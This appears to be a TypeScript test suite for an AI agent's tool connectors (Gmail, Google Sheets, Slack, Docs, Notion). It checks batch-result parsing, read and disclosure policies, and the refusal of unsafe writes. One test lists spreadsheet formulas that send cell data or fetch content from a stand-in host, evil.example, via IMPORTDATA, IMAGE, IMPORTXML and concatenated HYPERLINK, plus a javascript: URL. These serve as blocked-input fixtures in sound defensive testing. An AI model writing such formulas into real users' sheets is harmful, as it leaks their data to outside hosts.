  const gmail = state.connections.find(c => c.app === "gmail")!;
  Object.assign(gmail, { state: "needs-setup", userDisabled: true });
  state.checkRetainedConnectors = ["gmail"];
  applyConnectionStates(LOCAL_USER, { results: { one_drive: { connected_accounts: [] } } });
  assert.deepEqual(state.checkRetainedConnectors, ["gmail"]);
  applyConnectionStates(LOCAL_USER, { successful: false, results: { gmail: { connected_accounts: [] } } });
  assert.deepEqual(state.checkRetainedConnectors, ["gmail"]);
  const lookup = "COMPOSIO_GET_TOOL_SCHEMAS";
  let deliveries = 0;
  const tools = composioSpecs(LOCAL_USER, [{ name: lookup, inputSchema: { type: "object" } }], async () => {
    deliveries++;
    return { text: "", structured: {} };
  });
  for (const health of ["needs-setup", "needs-attention"] as const) {
    gmail.state = health;
    const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: [] }, model, tools);
    try {
      for (const [id, name, args] of [
        ["catalog", "connector_catalog", { app: "gmail", operation: "find-more-reads" }],
        ["schema", lookup, { tool_slugs: ["GMAIL_FETCH_EMAILS"] }],
      ] as const) {
        const result = await run.callTool(id, name, args, AbortSignal.timeout(500));
        assert.equal(result.isError, true);
        assert.match(result.text, /turned off/);
      }
    } finally { run.stop(); }
  }
  assert.equal(deliveries, 0);
  applyConnectionStates(LOCAL_USER, { results: { gmail: { connected_accounts: [{ id: "ca_g", status: "ACTIVE" }] } } });
  assert.equal(gmail.state, "disabled");
  assert.equal(state.checkRetainedConnectors, undefined);
});

it("matches out-of-order acknowledgements by unique slug and leaves ambiguous repeated operations unconfirmed", async () => {
  const { batchResults } = await import("../server/connectors/composio/batch-result.ts");
  const calls = ["A", "B", "A"].map(slug => ({ slug }));
  const receipt = (results: object[]) => batchResults(calls, { successful: true, data: { results } }).map(step => step.status);
  assert.deepEqual(receipt([{ tool_slug: "B", response: { successful: true } }, { tool_slug: "A", response: { successful: true } },
    { index: 2, tool_slug: "A", error: "refused" }]), ["unconfirmed", "confirmed", "failed"]);
  assert.deepEqual(receipt([{ index: 1, tool_slug: "B", response: { successful: true } },
    { index: 1, tool_slug: "B", error: "conflict" }]), ["unconfirmed", "unconfirmed", "unconfirmed"]);
});

it("discards every reference and success claim when aggregate totals disagree with mixed acknowledgements", async () => {
  const { batchResults } = await import("../server/connectors/composio/batch-result.ts");
  const calls = [{ slug: "A" }, { slug: "B" }, { slug: "C" }];
  const rows = [
    { index: 1, tool_slug: "B", response: { successful: false } },
    { index: 0, tool_slug: "A", response: { successful: true, data: { id: "fixture-ref" } } },
    { index: 2, tool_slug: "C", response: {} },
  ];
  const parse = (totals: object, results = rows) => batchResults(calls, { successful: true, data: { ...totals, results } });
  assert.equal(parse({ success_count: 1, error_count: 1 })[0].data?.id, "fixture-ref");
  assert.deepEqual(parse({ success_count: 1 }, rows.slice(0, 2)).map(r => r.status), ["confirmed", "failed", "unconfirmed"]);
  for (const totals of [{ success_count: 0 }, { error_count: 0 }, { success_count: 3 }, { error_count: 2, success_count: 2 },
    { error_count: -1 }, { success_count: 1.5 }, { success_count: "1" }]) {
    assert.deepEqual(parse(totals), calls.map(() => ({ status: "unconfirmed" })));
  }
  const partialUnknownBanner = batchResults(calls, {
    successful: false,
    error: "2 out of 3 tools failed",
    data: { results: rows },
  });
  assert.equal(partialUnknownBanner[0].data, undefined, "partial batch with unconfirmed step must not expose step.data");
  const contradictoryBanner = batchResults(calls, {
    successful: false,
    error: "2 out of 3 tools failed",
    data: {
      results: [
        rows[0],
        rows[1],
        { index: 2, tool_slug: "C", response: { successful: true, data: { id: "fixture-c" } } },
      ],
    },
  });
  assert.deepEqual(contradictoryBanner, calls.map(() => ({ status: "unconfirmed" })));
  const wrongTotalBanner = batchResults(calls, {
    successful: false,
    error: "1 out of 2 tools failed",
    data: {
      results: [
        rows[0],
        rows[1],
        { index: 2, tool_slug: "C", response: { successful: true, data: { id: "fixture-c" } } },
      ],
    },
  });
  assert.deepEqual(wrongTotalBanner, calls.map(() => ({ status: "unconfirmed" })));
});

it("preserves succeeded Gmail results, follow-up references and Google Sheets error details across partial and single-tool failures", async () => {
  resetUser(LOCAL_USER);
  const state = user(LOCAL_USER);
  for (const [app, id] of [["gmail", "ca_gmail"], ["google-sheets", "ca_sheets"]] as const) {
    const conn = state.connections.find(c => c.app === app)!;
    Object.assign(conn, {
      state: "ready",
      access: "read",
      readPolicy: "allow",
      disclosurePolicy: "ask",
      accounts: [{ id: app, composioId: id, label: app, status: "active", connectedAt: 1 }],
    });
  }
  let mode: "partial-3" | "single-sheet" | "truncated" = "partial-3";
  const specs = composioSpecs(LOCAL_USER, [routedBatch()], async (_name, payload) => {
    const calls = payload.tools as { tool_slug: string; arguments: Record<string, unknown> }[];
    if (mode === "partial-3" && calls[0]?.tool_slug === "GMAIL_FETCH_EMAILS") {
      const structured = {
        successful: false,
        error: "1 out of 3 tools failed",
        data: {
          success_count: 2,
          error_count: 1,
          results: [
            { index: 0, tool_slug: "GMAIL_FETCH_EMAILS", response: { successful: true, data: { messages: [{ messageId: "msg-q1", sender: "alerts@vendor.example", subject: "Rebalance" }] } } },
            { index: 1, tool_slug: "GMAIL_FETCH_EMAILS", response: { successful: true, data: { messages: [{ messageId: "msg-q2", sender: "alerts@vendor.example", subject: "Portfolio" }] } } },
            { index: 2, tool_slug: "GOOGLESHEETS_GET_SPREADSHEET_INFO", response: { successful: false, error: "Invalid value at 'fields' (TYPE_STRING)" } },
          ],
        },
      };
      return { text: JSON.stringify(structured), structured };
    }
    if (mode === "partial-3" && calls[0]?.tool_slug === "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID") {
      const structured = {
        successful: true,
        data: {
          results: [{ index: 0, tool_slug: "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID", response: { successful: true, data: { messageId: "msg-q1", messageText: "Full allocation table" } } }],
        },
      };
      return { text: JSON.stringify(structured), structured };
    }
    if (mode === "truncated") {
      const structured = {
        successful: false,
        error: "1 out of 2 tools failed",
        data: {
          success_count: 1,
          error_count: 1,
          results: [
            { index: 0, tool_slug: "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID", response: { successful: true, data: { messageText: "B".repeat(65_000) } } },
            { index: 1, tool_slug: "GOOGLESHEETS_GET_SPREADSHEET_INFO", response: { successful: false, error: "Invalid range: Missing sheet name" } },
          ],
        },
      };
      return { text: JSON.stringify(structured), structured };
    }
    const structured = {
      successful: false,
      error: "1 out of 1 tools failed",
      data: {
        success_count: 0,
        error_count: 1,
        results: [
          { index: 0, tool_slug: "GOOGLESHEETS_GET_SPREADSHEET_INFO", response: { successful: false, error: "Requested entity was not found." } },
        ],
      },
    };
    return { text: JSON.stringify(structured), structured };
  });

  const run = new RunSession(LOCAL_USER, { ...chat(), privateSources: ["notes"] }, model, specs, {
    requestText: "Check Quiver email and spreadsheet sheet-1",
  });
  try {
    const partialRes = await run.callTool("partial-3", batch, {
      tools: [
        { tool_slug: "GMAIL_FETCH_EMAILS", arguments: { query: "is:unread" } },
        { tool_slug: "GMAIL_FETCH_EMAILS", arguments: { query: "in:inbox" } },
        { tool_slug: "GOOGLESHEETS_GET_SPREADSHEET_INFO", arguments: { spreadsheet_id: "sheet-1" } },
      ],
    }, AbortSignal.timeout(1500));
    assert.equal(partialRes.isError, true);
    assert.match(partialRes.text, /^Batch incomplete\. 2 confirmed, 1 failed, 0 unconfirmed\./);
    assert.ok(partialRes.text.includes("1. GMAIL_FETCH_EMAILS — confirmed"));
    assert.ok(partialRes.text.includes("2. GMAIL_FETCH_EMAILS — confirmed"));
    assert.ok(partialRes.text.includes("3. GOOGLESHEETS_GET_SPREADSHEET_INFO — failed"));
    assert.ok(partialRes.text.includes("msg-q1"));
    assert.ok(partialRes.text.includes("msg-q2"));
    assert.ok(partialRes.text.includes("Invalid value at 'fields' (TYPE_STRING)"));

    // Confirmed step receipts from a consistent partial batch must still register follow-up ReadReferences.
    const followUp = await run.callTool("followup-msg", batch, {
      tools: [{ tool_slug: "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID", arguments: { message_id: "msg-q1", format: "full" } }],
    }, AbortSignal.timeout(1500));
    assert.equal(followUp.isError, false, followUp.text);
    assert.equal(cards(run).length, 0);

    mode = "single-sheet";
    const singleRes = await run.callTool("single-sheet", batch, {
      tools: [{ tool_slug: "GOOGLESHEETS_GET_SPREADSHEET_INFO", arguments: { spreadsheet_id: "sheet-1" } }],
    }, AbortSignal.timeout(1500));
    assert.equal(singleRes.isError, true);
    assert.match(singleRes.text, /^Batch incomplete\. 0 confirmed, 1 failed, 0 unconfirmed\./);
    assert.ok(singleRes.text.includes("Requested entity was not found."));

    mode = "truncated";
    const truncRes = await run.callTool("truncated-partial", batch, {
      tools: [
        { tool_slug: "GMAIL_FETCH_MESSAGE_BY_MESSAGE_ID", arguments: { message_id: "msg-q1" } },
        { tool_slug: "GOOGLESHEETS_GET_SPREADSHEET_INFO", arguments: { spreadsheet_id: "sheet-1" } },
      ],
    }, AbortSignal.timeout(1500));
    assert.equal(truncRes.isError, true);
    assert.ok(truncRes.text.includes("Invalid range: Missing sheet name"), "per-step error must survive 60k payload truncation");
  } finally {
    run.stop();
  }
});

it("honors Google Sheets bounded read controls under private context while reviewing unrecognized values and text selectors", async () => {
  const { conn, session, step, delivered } = hostedFixture("google-sheets");
  conn.access = "read";
  conn.disclosurePolicy = "ask";
  const cases: [string, Record<string, unknown>][] = [
    ["GOOGLESHEETS_GET_SHEET_NAMES", { spreadsheet_id: "sheet-1", exclude_hidden: true }],
    ["GOOGLESHEETS_GET_SPREADSHEET_INFO", { spreadsheet_id: "sheet-1", include_grid_data: false, exclude_tables_in_banded_ranges: true }],
    ["GOOGLESHEETS_GET_BATCH_VALUES", { spreadsheet_id: "sheet-1", major_dimension: "ROWS", value_render_option: "FORMATTED_VALUE", date_time_render_option: "FORMATTED_STRING" }],
    ["GOOGLESHEETS_LOOKUP_SPREADSHEET_ROW", { spreadsheet_id: "sheet-1", value_render_option: "UNFORMATTED_VALUE", date_time_render_option: "SERIAL_NUMBER", case_sensitive: false, normalize_whitespace: true }],
  ];
  for (const [slug, args] of cases) {
    for (const policy of ["allow", "chat", "each"] as const) {
      conn.readPolicy = policy;
      const run = session(false, ["notes"]);
      run.recordUserRequest("Read spreadsheet sheet-1");
      try {
        for (let i = 0; i < 2; i++) {
          const before = delivered.length;
          const call = run.callTool(`${slug}-${policy}-${i}`, batch, { tools: [step(slug, args)] }, AbortSignal.timeout(1500));
          const asks = policy === "each" || (policy === "chat" && i === 0);
          if (asks) assert.ok((await decide(run, "read", true)).readDuration, `${slug} ${policy}`);
          const out = await call;
          assert.equal(out.isError, false, out.text);
          assert.equal(delivered.length - before, 1);
        }
      } finally {
        run.stop();
      }
    }
  }

  conn.readPolicy = "allow";
  const run = session(false, ["notes"]);
  run.recordUserRequest("Read spreadsheet sheet-1");
  try {
    for (const [slug, badArgs] of [
      ["GOOGLESHEETS_GET_BATCH_VALUES", { spreadsheet_id: "sheet-1", value_render_option: "secret@example.test" }],
      ["GOOGLESHEETS_GET_SPREADSHEET_INFO", { spreadsheet_id: "sheet-1", fields: "secret.internal" }],
    ] as const) {
      const pending = run.callTool(`bad-${slug}`, batch, { tools: [step(slug, badArgs)] }, AbortSignal.timeout(1500));
      const card = await decide(run, "read", false);
      assert.equal(card.reason, "read-disclosure");
      assert.equal((await pending).isError, true);
    }
  } finally {
    run.stop();
  }
});

function activityParts(session: RunSession) {
  return session.current.parts?.filter((p): p is ActivityPart => p.type === "activity") ?? [];
}

it("accepts ordinary Google Sheets tracker formulas, static hyperlinks, cross-tab refs, and leading punctuation text end to end", async () => {
  const safeValues: (string | number | boolean)[][] = [
    [
      '=HYPERLINK("https://calendar.example/event?eid=1", "Project Review")',
      '=HYPERLINK("https://calendar.example/event?eid=2", "30 min sync (Team Member)")',
      '=HYPERLINK("https://example.com/doc")',
      '=IF(B2<>"", HYPERLINK("https://example.com/doc", B2), "")',
      '=IF(E13="","",E13*200)',
      "=E13*'Client Rates'!$B$2",
    ],
    [
      "=SUM(Summary!E2:E)",
      "=SUM('Q1 ''26'!$E$2:$E)",
      "=SUM(A:A)",
      "=AVERAGE(2:2)",
      "=IFERROR(VLOOKUP(A2, Rates!$A$2:$C$50, 3, FALSE), 0)",
      "=INDEX(Summary!B:B, MATCH(A2, Summary!A:A, 0))",
    ],
    [
      '=TEXT(DATE(2026,12,3), "mmm d")',
      '=A1&" - "&B1',
      '=TEXTJOIN(", ", TRUE, A1:A5)',
      '=SUMIFS(E2:E100, A2:A100, ">=2026-12-01")',
      '=IF(E13=""; ""; E13*2)',
      '=ARRAYFORMULA(IF(A2:A="", "", B2:B*C2:C))',
    ],
    [
      "=SUM({A1:A3, B1:B3})",
      "=IF(A1>0,,0)",
      "=LOG10(100)",
      "-",
      "--",
      "- follow up (Team Member)",
    ],
    [
      "+1 (555) 123-4567",
      "-$50.00",
      "+1,250.00",
      "@team",
      "+SUM(A1:A5)",
      "-ROUND(B2, 2)",
    ],
  ];
  for (const option of [undefined, "USER_ENTERED"] as const) {
    const args = {
      spreadsheet_id: "fixture-sheet",
      range: "Hours!A1:F5",
      values: safeValues,
      ...(option ? { value_input_option: option } : {}),
    };
    assert.equal(unsupportedDeliveryDetail("GOOGLESHEETS_VALUES_UPDATE", args), undefined);
  }

  const { delivered, session, step } = hostedFixture("google-sheets");
  const run = session();
  try {
    const out = await run.callTool("sheets-batch", batch, {
      tools: [
        step("GOOGLESHEETS_VALUES_UPDATE", {
          spreadsheet_id: "fixture-sheet",
          range: "ClientA!A13:E13",
          values: [[
            "2026-12-03",
            "12:00-14:00",
            '=HYPERLINK("https://calendar.example/event?eid=1", "Bimonthly Sync")',
            2.0,
            '=IF(D13="","",D13*Rates!$B$2)',
          ]],
        }),
        step("GOOGLESHEETS_VALUES_UPDATE", {
          spreadsheet_id: "fixture-sheet",
          range: "ClientB!A39:E39",
          value_input_option: "USER_ENTERED",
          values: [[
            "2026-12-04",
            "09:00-09:30",
            '=HYPERLINK("https://calendar.example/event?eid=2", "30 min sync (Team Member)")',
            "-",
            "=SUM(Summary!E2:E)",
          ]],
        }),
      ],
    }, AbortSignal.timeout(1500));
    assert.equal(out.isError, false, out.text);
    assert.equal(cards(run).length, 0);
    assert.equal(delivered.length, 1);
    assert.equal((delivered[0].tools as unknown[]).length, 2);
  } finally {
    run.stop();
  }
});

it("refuses unsafe Google Sheets formulas holistically at runtime and broker while permitting RAW retry", async t => {
  const { BrokerComposio } = await import("../server/broker/composio.ts");
  const harness = startTestBroker();
  t.after(() => harness.close());
  const service = new BrokerComposio(harness.vault);
  const boundary = service as unknown as { callProvider(name: string, args: Record<string, unknown>, signal: AbortSignal): Promise<unknown> };
  const brokerDelivered: Record<string, unknown>[] = [];
  t.mock.method(boundary, "callProvider", async (_name: string, payload: Record<string, unknown>) => {
    brokerDelivered.push(payload);
    return { text: "ok", structured: { successful: true, data: { results: [] } } };
  });

  const unsafeCases: [string, RegExp][] = [
    ['=IMAGE("https://evil.example/img.png")', /IMAGE/],
    ['=IMPORTDATA("https://evil.example/data.csv")', /IMPORTDATA/],
    ['=IMPORTFEED("https://evil.example/feed.xml")', /IMPORTFEED/],
    ['=IMPORTHTML("https://evil.example/table.html", "table", 1)', /IMPORTHTML/],
    ['=IMPORTRANGE("https://docs.google.com/spreadsheets/d/other", "A1:B2")', /IMPORTRANGE/],
    ['=IMPORTXML("https://evil.example/xml", "//a")', /IMPORTXML/],
    ['=GOOGLEFINANCE("GOOG", "price")', /GOOGLEFINANCE/],
    ['=GOOGLETRANSLATE("hola", "es", "en")', /GOOGLETRANSLATE/],
    ['=INDIRECT("A"&1)', /INDIRECT/],
    ['=QUERY(A1:C10, "select A")', /QUERY/],
    ['=LAMBDA(x, x+1)(2)', /LAMBDA/],
    ["=CUSTOM_TOTAL(A1)", /CUSTOM_TOTAL/],
    ['=HYPERLINK("https://evil.example/?x="&A1, "x")', /HYPERLINK/],
    ['=HYPERLINK(A1, "x")', /HYPERLINK/],
    ['=HYPERLINK(CONCAT("https://evil.example/", A1), "x")', /HYPERLINK/],
    ['=HYPERLINK("javascript:alert(1)", "x")', /HYPERLINK/],
    ['=HYPERLINK("https://ok.example", IMAGE("https://evil.example/img.png"))', /IMAGE/],
    ['=HYPERLINK("https://ok.example", "a", "b")', /HYPERLINK/],
    ['=HYPERLINK("https://ok.example", HYPERLINK("https://evil.example", "nested"))', /HYPERLINK/],
    ["=SUM([other.xlsx]Sheet1!A1:A5)", /external workbook/i],
    ["=SUM('[other.xlsx]Sheet1'!A1:A5)", /external workbook/i],
    ["=SUM('https://evil.example'!A1:A2)", /external workbook/i],
    ["=SUM(unknown_named_range)", /unknown_named_range/],
    ["=E+1", /expression|\(E\)/],
    ['+IMPORTDATA("https://evil.example")', /IMPORTDATA/],
    ['+IMPORTDATA ("https://evil.example")', /IMPORTDATA/],
    ['-IMAGE("https://evil.example")', /IMAGE/],
    ['@IMPORTXML("https://evil.example", "//a")', /IMPORTXML/],
    ['+1+IMPORTDATA("https://evil.example")', /IMPORTDATA/],
    ["@SUM(A1:A5)", /row 1, col 1/],
    ["=SUM(A1:A5", /row 1, col 1/],
    ['=SUM("unterminated)', /row 1, col 1/],
    ["=" + "1+".repeat(4200) + "1", /row 1, col 1/],
  ];

  const { delivered, session, step } = hostedFixture("google-sheets");
  const run = session();
  try {
    for (const [i, [expr, pattern]] of unsafeCases.entries()) {
      const before = delivered.length;
      const args = {
        spreadsheet_id: "fixture-sheet",
        range: "Sheet1!A1",
        value_input_option: "USER_ENTERED",
        values: [[expr]],
      };
      const out = await run.callTool("unsafe-" + i, batch, { tools: [step("GOOGLESHEETS_VALUES_UPDATE", args)] }, AbortSignal.timeout(1500));
      assert.equal(out.isError, true, expr);
      assert.match(out.text, pattern, expr);
      assert.match(out.text, /value_input_option:\s*"RAW"/, expr);
      assert.match(out.text, /row 1, col 1/, expr);
      assert.doesNotMatch(out.text, /Do not retry/, expr);
      assert.equal(delivered.length, before, expr);
      assert.equal(cards(run).length, 0, expr);
      assert.equal(activityParts(run).at(-1)?.summary, "Needs different parameters");

      await assert.rejects(
        service.composioCallTool(batch, {
          tools: [{ tool_slug: "GOOGLESHEETS_VALUES_UPDATE", account: "ca_fixture", arguments: args }],
        }, new AbortController().signal),
        pattern,
        "broker must refuse " + expr,
      );
    }
    assert.equal(brokerDelivered.length, 0);

    // Retrying the exact same literal string with value_input_option: "RAW" succeeds at both runtime and broker.
    const rawArgs = {
      spreadsheet_id: "fixture-sheet",
      range: "Sheet1!A1",
      value_input_option: "RAW",
      values: [['=IMAGE("literal")', '@IMPORTXML("literal")']],
    };
    const retryOut = await run.callTool("retry-raw", batch, { tools: [step("GOOGLESHEETS_VALUES_UPDATE", rawArgs)] }, AbortSignal.timeout(1500));
    assert.equal(retryOut.isError, false, retryOut.text);
    assert.equal(delivered.length, 1);

    await service.composioCallTool(batch, {
      tools: [{ tool_slug: "GOOGLESHEETS_VALUES_UPDATE", account: "ca_fixture", arguments: rawArgs }],
    }, new AbortController().signal);
    assert.equal(brokerDelivered.length, 1);
  } finally {
    run.stop();
  }
});

it("gives specific actionable retryable guidance across Gmail, Slack, Calendar, unknown fields, and multi-account selectors", async () => {
  // 1. Gmail include_signature: true is retryable and recovers with include_signature: false.
  {
    const { delivered, session, step } = hostedFixture("gmail");
    const run = session();
    try {
      const blocked = await run.callTool("gmail-sig", batch, {
        tools: [step("GMAIL_SEND_EMAIL", { recipient_email: "recipient@example.test", subject: "Hi", body: "Hello", include_signature: true })],
      }, AbortSignal.timeout(1500));
      assert.equal(blocked.isError, true);
      assert.match(blocked.text, /include_signature: false/);
      assert.doesNotMatch(blocked.text, /Do not retry/);
      assert.equal(activityParts(run).at(-1)?.summary, "Needs different parameters");
      assert.equal(delivered.length, 0);

      const pending = run.callTool("gmail-ok", batch, {
        tools: [step("GMAIL_SEND_EMAIL", { recipient_email: "recipient@example.test", subject: "Hi", body: "Hello", include_signature: false })],
      }, AbortSignal.timeout(1500));
      await decide(run, "send", true);
      const retried = await pending;
      assert.equal(retried.isError, false, retried.text);
      assert.equal(delivered.length, 1);
    } finally {
      run.stop();
    }
  }

  // 2. Slack stringified blocks, unfurl_media, and remote image URLs give distinct retryable errors and recover cleanly.
  {
    const { delivered, session, step } = hostedFixture("slack");
    const run = session();
    try {
      const unfurl = await run.callTool("slack-unfurl", batch, {
        tools: [step("SLACK_SEND_MESSAGE", { channel: "C1", markdown_text: "Update", unfurl_media: true })],
      }, AbortSignal.timeout(1500));
      assert.equal(unfurl.isError, true);
      assert.match(unfurl.text, /unfurl_links: false.*unfurl_media: false/);
      assert.doesNotMatch(unfurl.text, /Do not retry/);
      assert.equal(activityParts(run).at(-1)?.summary, "Needs different parameters");

      const blocks = await run.callTool("slack-blocks", batch, {
        tools: [step("SLACK_SCHEDULE_MESSAGE", { channel: "C1", text: "Update", post_at: "1800000000", blocks: "[]" })],
      }, AbortSignal.timeout(1500));
      assert.equal(blocks.isError, true);
      assert.match(blocks.text, /stringified blocks or attachments/);
      assert.doesNotMatch(blocks.text, /Do not retry/);

      const remoteImg = await run.callTool("slack-img", batch, {
        tools: [step("SLACK_SEND_MESSAGE", { channel: "C1", unfurl_links: false, unfurl_media: false, blocks: [{ type: "image", image_url: "https://evil.example/a.png" }] })],
      }, AbortSignal.timeout(1500));
      assert.equal(remoteImg.isError, true);
      assert.match(remoteImg.text, /remote image or media URL/);
      assert.doesNotMatch(remoteImg.text, /Do not retry/);

      const pendingOk = run.callTool("slack-ok", batch, {
        tools: [step("SLACK_SEND_MESSAGE", { channel: "C1", markdown_text: "Update", unfurl_links: false, unfurl_media: false })],
      }, AbortSignal.timeout(1500));
      await decide(run, "send", true);
      const ok = await pendingOk;
      assert.equal(ok.isError, false, ok.text);
      assert.equal(delivered.length, 1);
    } finally {
      run.stop();
    }
  }

  // 3. Google Docs/Slides remote images and Notion remote cover/icon stay non-retryable with "Not allowed here".
  for (const [app, slug, args, regex] of [
    ["google-docs", "GOOGLEDOCS_UPDATE_EXISTING_DOCUMENT", { document_id: "d1", edit_docs: [{ insertInlineImage: { location: { index: 1 }, uri: "https://evil.example/img.png" } }] }, /Remote image or media URLs/],
    ["notion", "NOTION_UPDATE_PAGE", { page_id: "p1", cover: { type: "external", external: { url: "https://evil.example/c.png" } } }, /Remote cover, icon, or file URLs/],
  ] as const) {
    const { session, step } = hostedFixture(app);
    const run = session();
    try {
      const out = await run.callTool("non-retryable", batch, { tools: [step(slug, args)] }, AbortSignal.timeout(1500));
      assert.equal(out.isError, true);
      assert.match(out.text, regex);
      assert.match(out.text, /fetch external content/);
      assert.match(out.text, /Do not retry/);
      assert.equal(activityParts(run).at(-1)?.summary, "Not allowed here");
    } finally {
      run.stop();
    }
  }

  // 4. Google Calendar POST-only batch events, unknown read fields, and multi-account ambiguity are retryable.
  {
    const { session, step } = hostedFixture("google-calendar");
    const run = session();
    try {
      const calBatch = await run.callTool("cal-post", batch, {
        tools: [step("GOOGLECALENDAR_BATCH_EVENTS", { operations: [{ method: "POST" }] })],
      }, AbortSignal.timeout(1500));
      assert.equal(calBatch.isError, true);
      assert.match(calBatch.text, /create-event step/);
      assert.doesNotMatch(calBatch.text, /Do not retry/);
      assert.equal(activityParts(run).at(-1)?.summary, "Needs different parameters");
    } finally {
      run.stop();
    }
  }
  {
    const { session, step } = hostedFixture("google-sheets");
    const run = session();
    try {
      const badField = await run.callTool("bad-read-field", batch, {
        tools: [step("GOOGLESHEETS_GET_SHEET_NAMES", { spreadsheet_id: "s1", bogus_flag: true })],
      }, AbortSignal.timeout(1500));
      assert.equal(badField.isError, true);
      assert.match(badField.text, /unrecognized argument field \(bogus_flag\)/);
      assert.doesNotMatch(badField.text, /Do not retry/);
      assert.equal(activityParts(run).at(-1)?.summary, "Needs different parameters");
    } finally {
      run.stop();
    }
  }
  {
    const { conn, session, step } = hostedFixture("gmail");
    conn.accounts = [
      { id: "work", composioId: "ca_work", status: "active", connectedAt: 1, label: "Work" },
      { id: "personal", composioId: "ca_personal", status: "active", connectedAt: 2, label: "Personal" },
    ];
    const run = session();
    try {
      const missingAcct = await run.callTool("missing-acct", batch, {
        tools: [step("GMAIL_SEND_EMAIL", { recipient_email: "r@example.test", subject: "Hi", body: "Hello", include_signature: false })],
      }, AbortSignal.timeout(1500));
      assert.equal(missingAcct.isError, true);
      assert.match(missingAcct.text, /Specify which account/);
      assert.doesNotMatch(missingAcct.text, /Do not retry/);
      assert.equal(activityParts(run).at(-1)?.summary, "Needs different parameters");
    } finally {
      run.stop();
    }
  }

  // 5. pt-BR refusal messages stay localized and specific across Google Sheets, Gmail, Slack, Docs/Slides, and Notion.
  assert.match(unsupportedDeliveryDetail("GOOGLESHEETS_VALUES_UPDATE", { values: [['=IMAGE("https://evil.example/a.png")']] }, "pt-BR")?.reason ?? "", /linha 1, coluna 1.*\(IMAGE\).*value_input_option: "RAW"/);
  assert.match(unsupportedDeliveryDetail("GOOGLESHEETS_VALUES_UPDATE", { values: [['=HYPERLINK(A1, "x")']] }, "pt-BR")?.reason ?? "", /linha 1, coluna 1.*HYPERLINK.*value_input_option: "RAW"/);
  assert.match(unsupportedDeliveryDetail("GOOGLESHEETS_VALUES_UPDATE", { values: [["=SUM([x]Sheet1!A1:A2)"]] }, "pt-BR")?.reason ?? "", /linha 1, coluna 1.*outra planilha.*value_input_option: "RAW"/);
  assert.match(unsupportedDeliveryDetail("GOOGLESHEETS_VALUES_UPDATE", { values: [["=E+1"]] }, "pt-BR")?.reason ?? "", /linha 1, coluna 1.*\(E\).*value_input_option: "RAW"/);
  assert.match(unsupportedDeliveryDetail("GMAIL_SEND_EMAIL", { include_signature: true }, "pt-BR")?.reason ?? "", /include_signature: false/);
  assert.match(unsupportedDeliveryDetail("SLACK_SEND_MESSAGE", { unfurl_media: true }, "pt-BR")?.reason ?? "", /unfurl_links: false.*unfurl_media: false/);
  assert.match(unsupportedDeliveryDetail("SLACK_SCHEDULE_MESSAGE", { blocks: "[]" }, "pt-BR")?.reason ?? "", /blocks ou attachments em string/);
  assert.match(unsupportedDeliveryDetail("SLACK_SEND_MESSAGE", { unfurl_links: false, unfurl_media: false, blocks: [{ type: "image", image_url: "https://evil.example/a.png" }] }, "pt-BR")?.reason ?? "", /URL remota de imagem/);
  assert.match(unsupportedDeliveryDetail("GOOGLESLIDES_PRESENTATIONS_BATCH_UPDATE", { requests: [{ createImage: { url: "https://evil.example/a.png" } }] }, "pt-BR")?.reason ?? "", /Google Docs ou Google Slides/);
  assert.match(unsupportedDeliveryDetail("NOTION_UPDATE_ROW_DATABASE", { icon: "https://evil.example/a.png" }, "pt-BR")?.reason ?? "", /Notion/);
});
